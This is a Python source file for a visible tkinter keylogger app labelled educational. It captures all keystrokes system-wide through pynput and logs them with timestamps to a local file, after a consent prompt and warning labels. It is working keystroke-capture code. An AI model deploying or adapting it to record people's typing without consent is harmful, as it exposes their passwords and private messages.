import tkinter as tk
from tkinter import messagebox, filedialog
from pynput.keyboard import Key, Listener
import datetime
import threading

class KeyloggerApp:
    def __init__(self, root):
        self.root = root
        self.root.title("Keylogger - Educational Use Only")
        self.root.geometry("500x600")
        self.root.configure(bg="#f0f0f0")
        self.listener = None
        self.is_logging = False

        # Warning label
        tk.Label(root, text="WARNING: For Educational Purposes Only", bg="#f0f0f0", fg="red", font=("Arial", 14, "bold")).pack(pady=10)
        tk.Label(root, text="Unauthorized use of keyloggers is illegal and unethical.\nEnsure explicit user consent.", bg="#f0f0f0", font=("Arial", 10)).pack(pady=5)

        # Log file input
        tk.Label(root, text="Log File Path:", bg="#f0f0f0", font=("Arial", 12)).pack(pady=10)
        self.file_frame = tk.Frame(root, bg="#f0f0f0")
        self.file_frame.pack(pady=5)
        self.file_entry = tk.Entry(self.file_frame, width=40)
        self.file_entry.insert(0, "keylog.txt")
        self.file_entry.pack(side=tk.LEFT, padx=5)
        tk.Button(self.file_frame, text="Browse", command=self.select_file, bg="#4CAF50", fg="white", font=("Arial", 10)).pack(side=tk.LEFT)

        # Log display
        tk.Label(root, text="Logged Keystrokes:", bg="#f0f0f0", font=("Arial", 12)).pack(pady=10)
        self.log_text = tk.Text(root, height=15, width=50, state="disabled")
        self.log_text.pack(pady=5)

        # Buttons
        self.start_button = tk.Button(root, text="Start Keylogger", command=self.start_logging, bg="#4CAF50", fg="white", font=("Arial", 12))
        self.start_button.pack(pady=10)
        self.stop_button = tk.Button(root, text="Stop Keylogger", command=self.stop_logging, bg="#f44336", fg="white", font=("Arial", 12), state="disabled")
        self.stop_button.pack(pady=10)

    def select_file(self):
        file_path = filedialog.asksaveasfilename(defaultextension=".txt", filetypes=[("Text files", "*.txt")])
        if file_path:
            self.file_entry.delete(0, tk.END)
            self.file_entry.insert(0, file_path)

    def on_press(self, key):
        try:
            if key == Key.space:
                key_str = "[SPACE]"
            elif key == Key.enter:
                key_str = "[ENTER]"
            elif key == Key.tab:
                key_str = "[TAB]"
            elif key == Key.backspace:
                key_str = "[BACKSPACE]"
            elif key == Key.esc:
                key_str = "[ESC]"
                self.stop_logging()
                return False
            else:
                key_str = str(key).replace("'", "")

            log_entry = f"[{datetime.datetime.now()}] Key: {key_str}\n"
            with open(self.file_entry.get(), "a") as f:
                f.write(log_entry)
            
            self.log_text.configure(state="normal")
            self.log_text.insert(tk.END, log_entry)
            self.log_text.configure(state="disabled")
            self.log_text.see(tk.END)
        except Exception as e:
            log_entry = f"[{datetime.datetime.now()}] Error: {str(e)}\n"
            with open(self.file_entry.get(), "a") as f:
                f.write(log_entry)
            self.log_text.configure(state="normal")
            self.log_text.insert(tk.END, log_entry)
            self.log_text.configure(state="disabled")
            self.log_text.see(tk.END)

    def start_logging(self):
        if not messagebox.askyesno("Consent Confirmation", "Do you have explicit consent to log keystrokes?\nThis tool is for educational purposes only."):
            return
        
        log_file = self.file_entry.get()
        if not log_file:
            messagebox.showerror("Error", "Please specify a log file path.")
            return
        
        try:
            with open(log_file, "a") as f:
                f.write(f"[{datetime.datetime.now()}] Keylogger started\n")
            self.is_logging = True
            self.start_button.configure(state="disabled")
            self.stop_button.configure(state="normal")
            self.listener = Listener(on_press=self.on_press)
            self.listener.start()
            self.log_text.configure(state="normal")
            self.log_text.insert(tk.END, f"[{datetime.datetime.now()}] Keylogger started\n")
            self.log_text.configure(state="disabled")
            self.log_text.see(tk.END)
        except Exception as e:
            messagebox.showerror("Error", f"Failed to start keylogger: {str(e)}")

    def stop_logging(self):
        if self.is_logging:
            try:
                if self.listener:
                    self.listener.stop()
                with open(self.file_entry.get(), "a") as f:
                    f.write(f"[{datetime.datetime.now()}] Keylogger stopped\n")
                self.log_text.configure(state="normal")
                self.log_text.insert(tk.END, f"[{datetime.datetime.now()}] Keylogger stopped\n")
                self.log_text.configure(state="disabled")
                self.log_text.see(tk.END)
                self.is_logging = False
                self.start_button.configure(state="normal")
                self.stop_button.configure(state="disabled")
            except Exception as e:
                messagebox.showerror("Error", f"Failed to stop keylogger: {str(e)}")

if __name__ == "__main__":
    root = tk.Tk()
    app = KeyloggerApp(root)
    root.mainloop()